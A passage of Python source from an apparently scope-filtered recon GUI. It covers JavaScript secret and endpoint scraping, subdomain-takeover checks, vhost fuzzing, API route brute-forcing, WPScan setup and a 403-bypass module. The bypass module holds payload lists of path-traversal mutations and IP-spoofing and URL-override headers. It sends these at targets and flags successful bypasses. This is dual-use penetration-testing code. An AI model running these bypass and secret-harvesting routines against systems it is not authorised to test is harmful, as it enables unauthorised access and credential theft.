                self.append(w, f"[!] {ju}: {e}\n")
                body = ""
            finally:
                try:
                    os.unlink(tmp.name)
                except OSError:
                    pass
            if not body:
                continue
            if body.lstrip()[:1] == "<" and re.match(r'\s*<(?:!doctype|html|head|body|!--)',
                                                    body, re.I):
                # a catch-all/error page served for a .js URL (often a path
                # scraped from a stack trace): not JavaScript
                self.append(w, f"[-] {ju}  ->  not JavaScript (HTML page), skipped\n")
                continue
            if beautify_on:
                pretty, method = beautify_js(body)
                if method in ("jsbeautifier", "js-beautify cli"):
                    body = pretty
                    os.makedirs(bdir, exist_ok=True)
                    stem = re.sub(r'\.js(\?.*)?$', '', re.sub(r'^https?://', '', ju), flags=re.I)
                    name = (sanitize_for_path(stem) or "script")[:120]
                    try:
                        with open(os.path.join(bdir, name + ".js"), "w") as bf:
                            bf.write(pretty)
                    except OSError:
                        pass
                elif method == "none" and not warned_no_beautify[0]:
                    warned_no_beautify[0] = True
                    self.append(w, "[*] No JS beautifier found — analyzing minified "
                                   "source. Install via Settings → Install missing tools "
                                   "(js-beautify) for readable output.\n")
            eps, secs = [], []
            if self.js_endpoints.get():
                eps = extract_js_endpoints(body)
            if self.js_secrets.get():
                secs = extract_js_secrets(body)
            if has_jsluice:
                try:
                    jr = subprocess.run(["jsluice", "urls", "-"], input=body,
                                        capture_output=True, text=True, timeout=20)
                    for line in jr.stdout.splitlines():
                        try:
                            eps.append(json.loads(line).get("url", ""))
                        except ValueError:
                            pass
                except (subprocess.SubprocessError, OSError):
                    pass
            all_ep.update(e for e in eps if e)
            for s in secs:
                if s not in all_sec:
                    all_sec.append(s)
            self.append(w, f"[+] {ju}  ->  {len(eps)} endpoints, {len(secs)} secrets\n")
        ep_file = os.path.join(outdir, "js_endpoints.txt")
        with open(ep_file, "w") as f:
            f.write("\n".join(sorted(all_ep)) + ("\n" if all_ep else ""))
        self.state.setdefault("js_endpoints", [])
        self.state["js_endpoints"] = sorted(all_ep)
        self.append(w, f"\n=== {len(all_ep)} unique endpoints -> {ep_file} ===\n")
        for e in sorted(all_ep):
            self.append(w, f"  {e}\n")
        if all_sec:
            sec_file = os.path.join(outdir, "js_secrets.txt")
            with open(sec_file, "w") as f:
                for lbl, v in all_sec:
                    f.write(f"{lbl}\t{v}\n")
            self.append(w, f"\n=== {len(all_sec)} possible secrets -> {sec_file} ===\n")
            for lbl, v in all_sec:
                self.append(w, f"  [{lbl}] {v}\n")
        else:
            self.append(w, "\n[*] No secrets matched.\n")
        if beautify_on and os.path.isdir(bdir):
            self.append(w, f"\n[*] Beautified JS saved in {bdir}/\n")
        self.update_status(f"JS analysis done: {len(all_ep)} endpoints, {len(all_sec)} secrets")

    # ---- Takeover ---- #
    def start_takeover(self):
        hosts = [h for h in self._lines_from(self.takeover_input)
                 if is_host(re.sub(r'^https?://', '', h).split("/")[0].split(":")[0])]
        hosts = self.scope_filter(hosts, self.outputs["takeover"])
        if not hosts:
            messagebox.showwarning("Input", "No valid in-scope hosts.")
            return
        self._launch(self.run_takeover, self.outputs["takeover"], (hosts,))

    def run_takeover(self, hosts):
        w = self.outputs["takeover"]
        # dnsx/subzy want bare hostnames (no scheme/path/port)
        hosts = [re.sub(r'^https?://', '', h).split("/")[0].split(":")[0] for h in hosts]
        outdir = self.state["outdir"] or self._new_outdir(hosts[0])
        infile = os.path.join(outdir, "takeover_hosts.txt")
        with open(infile, "w") as f:
            f.write("\n".join(hosts) + "\n")
        did = False
        if self.tko_dnsx.get() and self.require(w, "dnsx"):
            did = True
            self.append(w, "\n=== dnsx CNAME map ===\n")
            self.run_stream(self.augment(
                ["dnsx", "-l", infile, "-cname", "-resp", "-silent"], "dnsx"),
                w, outfile=os.path.join(outdir, "takeover_cnames.txt"))
        if self.tko_subzy.get() and self.has_tool("subzy"):
            did = True
            self.append(w, "\n=== subzy ===\n")
            self.run_stream(["subzy", "run", "--targets", infile, "--hide_fails"], w)
        elif self.tko_subzy.get():
            self.append(w, "[*] subzy not installed (optional) — skipping.\n")
        if self.tko_nuclei.get() and self.require(w, "nuclei"):
            did = True
            self.append(w, "\n=== nuclei takeover templates ===\n")
            self.run_stream(self.augment(
                ["nuclei", "-l", infile, "-tags", "takeover", "-silent"]
                + self.nuclei_oob_args(), "nuclei"),
                w, outfile=os.path.join(outdir, "takeover_nuclei.txt"))
        if did:
            self.append(w, f"\n[+] Takeover checks done -> {outdir}\n")
        self.update_status("Takeover check done.")

    # ---- Params (arjun) ---- #
    def start_params(self):
        urls = [u for u in self._lines_from(self.params_input) if is_url(u)]
        urls = self.scope_filter(urls, self.outputs["params"])
        if not urls:
            messagebox.showwarning("Input", "No valid in-scope URLs.")
            return
        self._launch(self.run_params, self.outputs["params"], (urls,))

    def run_params(self, urls):
        w = self.outputs["params"]
        if not self.require(w, "arjun"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', urls[0]).split("/")[0])
        infile = os.path.join(outdir, "arjun_urls.txt")
        with open(infile, "w") as f:
            f.write("\n".join(urls) + "\n")
        out = os.path.join(outdir, "arjun_params.txt")
        cmd = ["arjun", "-i", infile, "-oT", out,
               "-m", self.params_method.get(),
               "-t", str(max(1, self.params_threads.get()))]
        if self.gopts["rate"]:
            cmd += ["--rate-limit", str(self.gopts["rate"])]
        if self._proxy_url():
            self.append(w, "[*] Note: arjun has no proxy option; its traffic won't "
                           "go through Burp.\n")
        cmd = self.augment(cmd, "arjun")   # adds --headers
        self.update_status(f"arjun on {len(urls)} URL(s) ...")
        # arjun redraws "Processing chunks: n/N" with \r; each redraw would
        # become its own log line (100+ per URL).
        self.run_stream(cmd, w, on_line=lambda ln: None if "Processing chunks" in ln
                        else self.append(w, ln + "\n"))
        if os.path.isfile(out):
            self.append(w, f"\n[+] Parameters saved -> {out}\n")
        self.update_status("Param discovery done.")

    # ---- Vhost fuzzing ---- #
    def start_vhost(self):
        raw = self.vhost_target.get().strip()
        m = re.match(r'^(https?)://', raw, re.I)
        if m:   # an explicit scheme in the target wins over the checkbox
            self.vhost_https.set(m.group(1).lower() == "https")
        target = re.sub(r'^https?://', '', raw, flags=re.I).split("/")[0]
        domain = self.vhost_domain.get().strip().lstrip(".")
        wl = self.vhost_wordlist.get().strip()
        # target may carry a :port (e.g. an internal app on :8443) -> validate
        # the host part only, keep the full target for the request.
        host_only = target.rsplit(":", 1)[0] if re.search(r':\d+$', target) else target
        if not is_host(host_only):
            messagebox.showwarning("Input", "Enter a valid target host or IP "
                                           "(optionally host:port).")
            return
        if not is_domain(domain):
            messagebox.showwarning("Input", "Enter a valid base domain (e.g. example.com).")
            return
        if not os.path.isfile(wl):
            messagebox.showwarning("Wordlist", f"Wordlist not found:\n{wl}")
            return
        if not self.scope_filter([domain], self.outputs["vhost"]):
            messagebox.showwarning("Scope", f"{domain} is out of scope.")
            return
        self._launch(self.run_vhost, self.outputs["vhost"], (target, domain, wl))

    def run_vhost(self, target, domain, wl):
        """Host-header vhost fuzzing with ffuf.

        ffuf's own -ac isn't used: on vhost fuzzing it misfires both ways.
        Catch-all pages that echo the Host header change size with every
        word, and its words/lines fallback then hides real vhosts whose page
        happens to share a word count. Instead GhostRecon probes random
        labels of different lengths first and models the server's default
        response per status code (incl. "size grows with the label", and the
        redirect Location with the label masked out)."""
        w = self.outputs["vhost"]
        if not self.require(w, "ffuf"):
            return
        outdir = self.state["outdir"] or self._new_outdir(domain)
        scheme = "https" if self.vhost_https.get() else "http"
        host, port = (target.rsplit(":", 1) if re.search(r':\d+$', target)
                      else (target, ""))
        port_n = int(port) if port else (443 if scheme == "https" else 80)

        try:
            ip = socket.gethostbyname(host)
        except OSError as e:
            self.append(w, f"[!] Could not resolve {host}: {e}\n")
            self.update_status("Vhost fuzzing: target did not resolve.")
            return
        connect = target
        if scheme == "https" and not IP_RE.match(host):
            # ffuf sends the URL's hostname as TLS SNI for every request (its
            # -sni can't take FUZZ). With SNI=<target> Apache answers 421 to
            # every other Host, so connect by IP: no SNI, Host header decides.
            connect = ip + (f":{port}" if port else "")
            self.append(w, f"[*] HTTPS: connecting to {host} by IP ({ip}) so no SNI is "
                           "sent — otherwise servers like Apache reply 421 to every "
                           "other Host header.\n")
        url = f"{scheme}://{connect}/"

        common = ["-H", f"Host: FUZZ.{domain}", "-noninteractive", "-json", "-mc", "all"]
        if self.gopts["rate"]:
            common += ["-rate", str(self.gopts["rate"])]
        if self._proxy_url():
            common += ["-x", self._proxy_url()]
        for h in self._all_headers():
            if not h.lower().startswith("host:"):
                common += ["-H", h]

        # --- 1) calibrate: what does an unknown vhost look like? ------------ #
        rnd = lambda n: "".join(random.choices(string.ascii_lowercase + string.digits, k=n))
        recs = []

        def probe(labels):
            tmp = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
            tmp.write("\n".join(labels) + "\n")
            tmp.close()
            try:
                self.run_stream(["ffuf", "-u", url, "-w", tmp.name] + common, w,
                                echo=False, merge_stderr=False,
                                on_line=lambda ln: self._vhost_rec(ln, domain, recs.append))
            finally:
                os.unlink(tmp.name)

        self.append(w, f"[*] Target {url}  Host: FUZZ.{domain}\n"
                       "[*] Calibrating with random vhosts ...\n")
        probe([rnd(n) for n in (6, 9, 13, 18, 24, 31)])
        if self.stop_requested:
            return
        if not recs:
            self._vhost_unreachable(w, url, ip, port_n, scheme, common)
            return
        model = self._vhost_baseline(recs)
        if any(not m["fit"] for m in model.values()):
            # size isn't predictable -> sample more to learn its real range
            probe([rnd(random.randint(5, 30)) for _ in range(24)])
            model = self._vhost_baseline(recs)
        for code, m in sorted(model.items()):
            if m["fit"] and m["fit"][0]:
                how = (f"size = {m['fit'][1]} + {m['fit'][0]}×len(label) "
                       "(default page echoes the Host header)")
            elif m["fit"]:
                how = f"size {m['fit'][1]}"
            else:
                how = f"size varies {m['min']}–{m['max']} (dynamic page; using a range)"
            loc = next(iter(m["loc"])) if len(m["loc"]) == 1 else ""
            self.append(w, f"[*] Baseline [{code}]: {how}"
                           f"{f', redirects to {loc}' if loc else ''}\n")

        # --- 2) fuzz ------------------------------------------------------- #
        total = self._count_words(wl)
        out = os.path.join(outdir, f"vhosts_{sanitize_for_path(domain)}.txt")
        raw = os.path.join(outdir, f"vhosts_{sanitize_for_path(domain)}.json")
        self.update_status(f"Fuzzing vhosts on {target} for *.{domain} ...")
        cmd = ["ffuf", "-u", url, "-w", wl, "-ic", "-o", raw, "-of", "json"] + common
        hits, seen = [], [0]
        step = max(100, total // 20)
        t0 = time.time()

        def on_rec(r):
            seen[0] += 1
            if not self._vhost_is_baseline(r, model):
                hits.append(r)
                loc = f" -> {r['redirectlocation']}" if r.get("redirectlocation") else ""
                self.append(w, f"[+] {r['host']}  [{r['status']}]  {r['length']} B{loc}\n")
            if seen[0] % step == 0:
                el = time.time() - t0
                self.append(w, f"    ... {seen[0]}/{total} tested "
                               f"({seen[0] / el if el else 0:.0f} req/s), "
                               f"{len(hits)} hit(s)\n")
                self.update_status(f"Vhosts: {seen[0]}/{total} tested, {len(hits)} hit(s)")

        self.run_stream(cmd, w, merge_stderr=False,
                        on_line=lambda ln: self._vhost_rec(ln, domain, on_rec))

        missing = total - seen[0]
        if missing > 0 and not self.stop_requested:
            self.append(w, f"[!] {missing} of {total} requests got no response "
                           "(timeouts / connection errors / rate limiting).\n")
        if len(hits) > 25 and len(hits) > 0.2 * max(seen[0], 1):
            self.append(w, f"[!] {len(hits)} of {seen[0]} words differ from the baseline — "
                           "the default response isn't stable (WAF, rate limiting, "
                           "load balancer), so these are likely noise.\n")
        with open(out, "w") as f:
            for r in hits:
                f.write(f"{r['host']}\t{r['status']}\t{r['length']}\t"
                        f"{r.get('redirectlocation', '')}\n")
        if hits:
            self.append(w, f"\n[+] {len(hits)} candidate vhost(s) -> {out}\n")
            self.state["vhosts"] = [r["host"] for r in hits]
        else:
            self.append(w, f"\n[*] No vhosts differed from the baseline "
                           f"({seen[0]} tested).\n")
        self.update_status(f"Vhost fuzzing done: {len(hits)} candidate(s) -> {out}")

    @staticmethod
    def _vhost_rec(line, domain, sink):
        """Parse one ffuf -json line, tag it with its vhost label, pass it on."""
        try:
            r = json.loads(line)
        except ValueError:
            return
        h = (r.get("host") or "").lower()
        suffix = "." + domain.lower()
        r["host"] = h
        r["_label"] = h[:-len(suffix)] if h.endswith(suffix) else h
        sink(r)

    @staticmethod
    def _vhost_loc(r):
        """Redirect Location with the fuzzed label masked, so 'redirect to
        https://<same host>/' compares equal across words."""
        loc = (r.get("redirectlocation") or "").lower()
        # mask the whole host, not the bare label ("s" would also hit "https")
        return loc.replace(r["host"], "§") if r["host"] else loc

    @classmethod
    def _vhost_baseline(cls, recs):
        model = {}
        by = {}
        for r in recs:
            by.setdefault(r.get("status"), []).append(r)
        for code, rs in by.items():
            fit = None
            for n in range(5):   # size = a + n*len(label): host echoed n times
                a = {r.get("length", 0) - n * len(r["_label"]) for r in rs}
                if len(a) == 1:
                    fit = (n, a.pop())
                    break
            lens = [r.get("length", 0) for r in rs]
            model[code] = {"fit": fit, "min": min(lens), "max": max(lens),
                           "words": {r.get("words") for r in rs},
                           "lines": {r.get("lines") for r in rs},
                           "loc": {cls._vhost_loc(r) for r in rs}}
        return model

    @classmethod
    def _vhost_is_baseline(cls, r, model):
        m = model.get(r.get("status"))
        if m is None:
            return False                       # a status the default never gives
        if cls._vhost_loc(r) not in m["loc"]:
            return False                       # redirects somewhere else
        size = r.get("length", 0)
        if m["fit"]:
            n, a = m["fit"]
            return size == a + n * len(r["_label"])
        # Dynamic default page (nonce/CSRF token/timestamp): sizes jitter but
        # the page's shape usually doesn't. Same word+line count -> allow a
        # wide size window; otherwise only a tight one around what was seen.
        spread = m["max"] - m["min"]
        pad = spread + 64 if (r.get("words") in m["words"]
                              and r.get("lines") in m["lines"]) else max(16, spread // 2)
        return m["min"] - pad <= size <= m["max"] + pad

    def _vhost_unreachable(self, w, url, ip, port, scheme, common):
        """Calibration got zero responses: say why instead of 'no vhosts'."""
        try:
            socket.create_connection((ip, port), timeout=6).close()
        except OSError as e:
            other = "off" if scheme == "https" else "on"
            self.append(w, f"[!] Cannot connect to {ip}:{port} ({e}).\n"
                           f"    Check the host/port, or turn 'Use HTTPS' {other}.\n")
            self.update_status("Vhost fuzzing: target unreachable.")
            return
        # Port is open but ffuf got nothing back: surface ffuf's own error.
        try:
            p = subprocess.run(["ffuf", "-u", url, "-w", "-"]
                               + [a for a in common if a != "-json"],
                               input="ghostreconprobe\n",
                               capture_output=True, text=True, timeout=40)
            lines = [strip_ansi(ln).strip() for ln in
                     (p.stderr + p.stdout).replace("\r", "\n").splitlines()]
            errs = [ln for ln in lines if not ln.startswith("::")   # banner/progress
                    and re.search(r'error|fail|invalid|refused|tls|x509|timeout', ln, re.I)]
        except Exception as e:
            errs = [str(e)]
        self.append(w, f"[!] {ip}:{port} is open but ffuf got no HTTP response"
                       f"{' over TLS' if scheme == 'https' else ''}.\n")
        for ln in errs[-5:]:
            self.append(w, f"    {ln}\n")
        if not errs:
            self.append(w, "    Wrong protocol? Try toggling 'Use HTTPS'. If a proxy is "
                           "set in Settings, check that it's running.\n")
        self.update_status("Vhost fuzzing: no response from target.")

    # ---- kite wordlist download ---- #
    def start_kite_download(self):
        big = messagebox.askyesno(
            "Download kite wordlists",
            "Download routes-small.kite (~0.4 MB) now.\n\n"
            "Also download routes-large.kite (~36 MB download, ~190 MB on disk)?")
        self._launch(self.download_kite_wordlists, self.outputs["api"], (big,))

    def download_kite_wordlists(self, include_large):
        import tarfile
        w = self.outputs["api"]
        if not self.require(w, "curl"):
            return
        os.makedirs(self.KITE_DIR, exist_ok=True)
        wanted = ["routes-small.kite.tar.gz"]
        if include_large:
            wanted.append("routes-large.kite.tar.gz")
        for arc in wanted:
            if self.stop_requested:
                break
            dest = os.path.join(self.KITE_DIR, arc)
            kite = arc[:-len(".tar.gz")]
            self.append(w, f"[*] Downloading {arc} ...\n")
            self.update_status(f"Downloading {arc} ...")
            self.run_stream(["curl", "-fL", "--progress-bar", "-o", dest,
                             self.KITE_CDN + arc], w, merge_stderr=True)
            if not os.path.isfile(dest) or os.path.getsize(dest) == 0:
                self.append(w, f"[!] Download of {arc} failed.\n")
                continue
            try:
                with tarfile.open(dest) as tf:
                    member = next((m for m in tf.getmembers()
                                   if m.name.endswith(".kite")), None)
                    if member:
                        member.name = os.path.basename(member.name)  # flatten
                        tf.extract(member, self.KITE_DIR)
                os.remove(dest)   # drop the archive once extracted
            except (tarfile.TarError, OSError) as e:
                self.append(w, f"[!] Could not extract {arc}: {e}\n")
                continue
            kpath = os.path.join(self.KITE_DIR, kite)
            if os.path.isfile(kpath):
                size = os.path.getsize(kpath) // (1024 * 1024)
                self.append(w, f"[+] {kite} ready ({size} MB) -> {kpath}\n")
        # Sweep any leftover archives (from older runs or a failed extract) so
        # the file picker can't offer a .tar.gz as a wordlist -> 'illegal
        # wireType 7'.
        import glob as _glob
        for stray in _glob.glob(os.path.join(self.KITE_DIR, "*.tar.gz")):
            try:
                os.remove(stray)
            except OSError:
                pass
        small = os.path.join(self.KITE_DIR, "routes-small.kite")
        if os.path.isfile(small):
            self.master.after(0, lambda: self.api_wordlist.set(small))
            self.append(w, f"[*] Wordlist set to {small}\n")
        self.update_status("kite wordlists ready.")

    # ---- API routes (kiterunner) ---- #
    def start_kiterunner(self):
        targets = [t for t in self._lines_from(self.api_input)
                   if is_host(re.sub(r'^https?://', '', t).split("/")[0].split(":")[0])]
        targets = self.scope_filter(targets, self.outputs["api"])
        if not targets:
            messagebox.showwarning("Input", "No valid in-scope API hosts.")
            return
        wl = self.api_wordlist.get().strip()
        an = self.api_assetnote.get().strip()
        if not an and not os.path.isfile(wl):
            messagebox.showwarning("Wordlist", "Choose a .kite/.txt wordlist file, or set "
                                              "an Assetnote wordlist name (-A).")
            return
        if not an:
            problem = self._kite_wordlist_problem(wl)
            if problem:
                messagebox.showwarning("Wordlist", problem)
                return
        self._launch(self.run_kiterunner, self.outputs["api"], (targets, wl, an))

    @staticmethod
    def _kite_wordlist_problem(path):
        """Return a human-readable reason `path` can't be a kiterunner -w
        wordlist, or None if it looks usable. kiterunner protobuf-decodes a
        .kite file; a compressed/corrupt file yields the cryptic
        'illegal wireType 7' (gzip magic 0x1f -> wire type 7)."""
        try:
            with open(path, "rb") as f:
                head = f.read(4)
        except OSError as e:
            return f"Can't read the wordlist file: {e}"
        if not head:
            return "The wordlist file is empty."
        if head[:2] == b"\x1f\x8b":
            return ("That file is a gzip archive (e.g. routes-small.kite.tar.gz), "
                    "not an extracted .kite wordlist. kiterunner can't decode it "
                    "and reports 'illegal wireType 7'.\n\n"
                    "Pick the extracted *.kite file instead (same folder, no "
                    ".tar.gz), or re-fetch the wordlists from Settings.")
        if head[:2] == b"PK":
            return ("That's a .zip archive. Extract the .kite file from it and "
                    "select that instead.")
        if head[:4] == b"BZh" or head[:5] == b"\xfd7zXZ":
            return ("That file is compressed (bzip2/xz). Extract the .kite "
                    "wordlist and select that instead.")
        return None

    def run_kiterunner(self, targets, wl, an):
        w = self.outputs["api"]
        if not self.require(w, "kr"):
            self.append(w, "[*] kiterunner (kr) isn't installed. Install via Settings → "
                           "Install missing tools, or grab a release binary from "
                           "https://github.com/assetnote/kiterunner/releases\n")
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', targets[0]).split("/")[0])
        infile = os.path.join(outdir, "kr_targets.txt")
        with open(infile, "w") as f:
            f.write("\n".join(targets) + "\n")
        out = os.path.join(outdir, "kiterunner.txt")
        # `kr scan -w` only reads .kite/.json route files; a plain .txt
        # wordlist has to go through `kr brute` instead.
        plain = bool(not an and not wl.lower().endswith((".kite", ".json")))
        cmd = ["kr", "brute" if plain else "scan", infile, "-o", "text",
               "-d", str(max(1, self.api_depth.get())),
               "-x", str(max(1, self.api_conns.get()))]
        if an:
            cmd += ["-A", an]      # named Assetnote wordlist (auto-downloads)
        else:
            cmd += ["-w", wl]      # local .kite (scan) or .txt (brute)
        if self.gopts["rate"]:     # kr throttles by delay, not req/s
            cmd += ["--delay", f"{max(1, int(1000 / self.gopts['rate']))}ms"]
        if self._proxy_url():
            self.append(w, "[*] Note: kiterunner has no proxy option; its traffic "
                           "won't go through Burp.\n")
        cmd = self.augment(cmd, "kr")   # headers
        self.update_status(f"kiterunner on {len(targets)} host(s) ...")
        self.append(w, f"[*] Scanning {len(targets)} host(s) with "
                       f"{'Assetnote ' + an if an else os.path.basename(wl)}\n")
        self.run_stream(cmd, w, outfile=out)
        self.append(w, f"\n[+] kiterunner done -> {out}\n")
        self.update_status("API route scan done.")

    # ---- 403 bypass ---- #
    BYPASS_PATHS = [
        # trailing / dot / slash tricks
        "{p}/", "{p}/.", "{p}//", "{p}/./", "{p}/%2e/", "{p}/%2f/",
        "{p}/.randomstring", "{p}/*", "{p}/?", "{p}/..;/", "{p};/", "{p};",
        # whitespace & null/newline
        "{p}%20", "{p}%09", "{p}%00", "{p}%0a", "{p}%0d", "{p}%2500",
        # query / fragment truncation
        "{p}?", "{p}#", "{p}%23", "{p}?x=1",
        # extension / semicolon tricks (Spring, IIS, ...)
        "{p}.json", "{p}.html", "{p}.css", "{p}.js", "{p};.css", "{p};.json",
        "{p}%2e.json", "{p}/~",
        # traversal + single/double url-encoding
        "{p}..%2f", "{p}%2e%2e%2f", "{p}%2e%2e/", "{p}..%252f", "{p}%252e%252e%252f",
        "{p}/..%00/", "{p}/..;/..;/",
        # leading tricks (prepend to path)
        "/%2e{p}", "/%2f{p}", "//{p}", "/.{p}", "/{p}/..",
    ]
    # IP-spoof headers: every name is tried with every value below.
    BYPASS_IP_HEADERS = [
        "X-Forwarded-For", "X-Forwarded-Host", "X-Originating-IP",
        "X-Remote-IP", "X-Remote-Addr", "X-Client-IP", "X-Host",
        "X-Real-IP", "X-ProxyUser-Ip", "True-Client-IP",
        "Cluster-Client-IP", "X-Forwarded-Server", "Forwarded-For",
        "X-Custom-IP-Authorization",
    ]
    BYPASS_IP_VALUES = [
        "127.0.0.1", "localhost", "0.0.0.0", "127.0.0.1:80", "127.0.0.1:443",
        "0177.0.0.1", "2130706433", "::1",
    ]
    # path-override headers: value is set to the forbidden request path.
    BYPASS_PATH_HEADERS = [
        "X-Original-URL", "X-Rewrite-URL", "X-Override-URL",
        "X-Originating-URL", "X-Forwarded-Path", "Request-Uri", "Base-Url",
    ]
    # prefix headers (reverse-proxy path prefix, e.g. Spring X-Forwarded-Prefix):
    # each name is tried with every prefix value below.
    BYPASS_PREFIX_HEADERS = [
        "X-Forwarded-Prefix", "X-Forwarded-Path-Prefix",
    ]
    BYPASS_PREFIX_VALUES = ["/", "/..", "/..;", "/%2e%2e", "/;"]
    # method-override headers: value is set to a benign method.
    BYPASS_METHOD_HEADERS = [
        "X-HTTP-Method-Override", "X-HTTP-Method", "X-Method-Override",
    ]
    # verbs tried as a direct method change (the forbidden GET may be allowed
    # under another verb). OPTIONS / HEAD / TRACE are not sent: a 2xx to them
    # is normal on forbidden resources (an Allow list, no body, or an echo of
    # the request) and never shows the resource itself.
    BYPASS_VERBS = ("POST", "PUT", "PATCH")

    def start_bypass(self):
        urls = [u for u in self._lines_from(self.bypass_input) if is_url(u)]
        urls = self.scope_filter(urls, self.outputs["bypass"])
        if not urls:
            messagebox.showwarning("Input", "No valid in-scope URLs.")
            return
        self._launch(self.run_bypass, self.outputs["bypass"], (urls,))

    def run_bypass(self, urls):
        w = self.outputs["bypass"]
        if not self.require(w, "curl"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', urls[0]).split("/")[0])
        thorough = self.bypass_thorough.get()
        # Fast mode trims the IP-header matrix and method-override verbs;
        # thorough mode fires the full lists.
        if thorough:
            ip_headers, ip_values = self.BYPASS_IP_HEADERS, self.BYPASS_IP_VALUES
            mo_verbs = ("GET", "POST")
        else:
            ip_headers = ["X-Forwarded-For", "X-Forwarded-Host", "X-Real-IP",
                          "X-Client-IP", "X-Originating-IP", "True-Client-IP",
                          "X-Host", "X-Custom-IP-Authorization"]
            ip_values = ["127.0.0.1", "localhost", "::1"]
            mo_verbs = ("GET",)
        self.append(w, f"[*] Mode: {'thorough' if thorough else 'fast'}\n")
        results = []
        for url in urls:
            if self.stop_requested:
                break
            base = re.sub(r'^(https?://[^/]+)(/.*)?$', r'\1', url)
            path = url[len(base):] or "/"
            orig_code, orig_size, orig_body = self._curl_probe(url, want_body=True)
            self.append(w, f"\n=== {url}  (baseline [{orig_code}] {orig_size} B) ===\n")
            if orig_code not in ("401", "403"):
                self.append(w, f"  [skip] baseline is {orig_code or 'no response'}, not "
                               "401/403 — nothing to bypass.\n")
                results.append((url, orig_code, []))
                continue
            # What the server answers for paths that don't exist, shaped like
            # the mutations below. A catch-all/SPA returns 200 for all of them,
            # and that page is not a bypass.
            rnd = self._rand_token(8)
            stem = path.rstrip("/") or ""
            decoys = []
            for dp in dict.fromkeys(  # paths only; dedupe when the path is "/"
                    "/" + d.lstrip("/") for d in (f"/{rnd}", f"{stem}/{rnd}", f"{stem}{rnd}",
                                                  f"{stem}.{rnd}", f"/{rnd}{stem}")):
                c, _s, b = self._curl_probe(base + dp, want_body=True)
                if c and c[0] == "2":
                    decoys.append(self._strip_echo(b, dp))
            if decoys:
                self.append(w, f"  [*] {len(decoys)} nonexistent path(s) return 2xx "
                               "(catch-all) — those pages are ignored.\n")
            # Mutations like /x/.. or /x/..;/ resolve to a parent on many
            # servers: a 200 directory listing or home page there is the
            # parent, not the forbidden resource.
            parents = []
            segs = [s for s in stem.split("/") if s]
            for n in range(len(segs) - 1, -1, -1):
                pp = "/" + "/".join(segs[:n]) + ("/" if n else "")
                c, _s, b = self._curl_probe(base + pp, want_body=True)
                if c and c[0] == "2":
                    parents.append(self._strip_echo(b, pp))
            decoys += parents
            wins = []

            def _try(desc, probe_url, method="GET", **kw):
                if self.stop_requested:
                    return
                code, size, body = self._curl_probe(probe_url, method=method,
                                                    want_body=True, **kw)
                # Only a 2xx WITH the resource counts: a 3xx is usually "add a
                # slash" or "go log in", OPTIONS/HEAD carry no content, and
                # 201/202/204 mean the verb did its own job (POST /api/Users
                # registering an account), not that the forbidden page opened.
                if code not in ("200", "203", "206") or method in ("OPTIONS", "HEAD"):
                    return
                sent = urlsplit(probe_url).path or "/"
                body = self._strip_echo(body, sent)
                if self._similar(body, self._strip_echo(orig_body, path)) or \
                        any(self._similar(body, d) for d in decoys):
                    return   # the forbidden page again, or the catch-all page
                wins.append((desc, code, size))
                self.append(w, f"  [BYPASS] {desc}  -> [{code}] {size} B\n")

            # path mutations
            for tmpl in self.BYPASS_PATHS:
                if self.stop_requested:
                    break
                mut = tmpl.format(p=path)
                _try(f"path {mut}", base + mut)
            # case mutation of the last path segment (/Admin, /ADMIN)
            seg = path.rstrip("/").rsplit("/", 1)
            if len(seg) == 2 and seg[1]:
                head, last = seg[0], seg[1]
                for variant in {last.upper(), last.capitalize(), last.swapcase()}:
                    if self.stop_requested:
                        break
                    if variant != last:
                        cm = f"{head}/{variant}"
                        _try(f"case {cm}", base + cm)
            # IP-spoof headers (name x value)
            for name in ip_headers:
                if self.stop_requested:
                    break
                for val in ip_values:
                    if self.stop_requested:
                        break
                    _try(f"header {name}: {val}", url, extra_headers=[f"{name}: {val}"])
            # path-override headers (value = forbidden path)
            for name in self.BYPASS_PATH_HEADERS:
                if self.stop_requested:
                    break
                _try(f"header {name}: {path}", url, extra_headers=[f"{name}: {path}"])
            # prefix headers (reverse-proxy path prefix, e.g. X-Forwarded-Prefix)
            for name in self.BYPASS_PREFIX_HEADERS:
                if self.stop_requested:
                    break
                for pv in self.BYPASS_PREFIX_VALUES:
                    if self.stop_requested:
                        break
                    _try(f"header {name}: {pv}", url, extra_headers=[f"{name}: {pv}"])
            # method-override headers (keep GET verb, override via header)
            for name in self.BYPASS_METHOD_HEADERS:
                if self.stop_requested:
                    break
                for mv in mo_verbs:
                    if self.stop_requested:
                        break
                    _try(f"header {name}: {mv}", url, extra_headers=[f"{name}: {mv}"])
            # method change (alternative verbs)
            for method in self.BYPASS_VERBS:
                if self.stop_requested:
                    break
                _try(f"method {method}", url, method=method)
            if not wins:
                self.append(w, "  no bypass found.\n")
            results.append((url, orig_code, wins))
        out = os.path.join(outdir, "bypass_403.txt")
        with open(out, "w") as f:
            for url, oc, wins in results:
                f.write(f"{url} (baseline {oc})\n")
                for desc, code, size in wins:
                    f.write(f"  BYPASS {desc} -> {code} {size}B\n")
        total = sum(len(wn) for _, _, wn in results)
        self.append(w, f"\n[+] {total} bypass(es) across {len(urls)} URL(s) -> {out}\n")
        self.update_status(f"403 bypass done: {total} hit(s).")

    # ---- WPScan ---- #
    def start_wpscan(self):
        url = self.wpscan_url.get().strip()
        if not url.startswith("http"):
            url = "https://" + url
        host = re.sub(r'^https?://', '', url).split("/")[0].split(":")[0]
        if not is_host(host):
            messagebox.showwarning("Input", "Enter a valid WordPress URL.")
            return
        if not self.scope_filter([host], self.outputs["wpscan"]):
            messagebox.showwarning("Scope", f"{host} is out of scope.")
            return
        self._launch(self.run_wpscan, self.outputs["wpscan"], (url,))

    def run_wpscan(self, url):
        w = self.outputs["wpscan"]
        if not self.require(w, "wpscan"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', url).split("/")[0])
        out = os.path.join(outdir, "wpscan.txt")
        # wpscan wants a comma list (-e vp,u); "vpu" aborts the whole scan
        enum = ",".join(c for c, v in self.wp_enum.items() if v.get())
        cmd = ["wpscan", "--url", url, "--no-banner", "--disable-tls-checks",
               "-f", "cli-no-color", "-o", out]
        if enum:
            cmd += ["-e", enum]
        if self.wp_stealth.get():
            cmd += ["--stealthy"]
        if self.wp_token.get().strip():
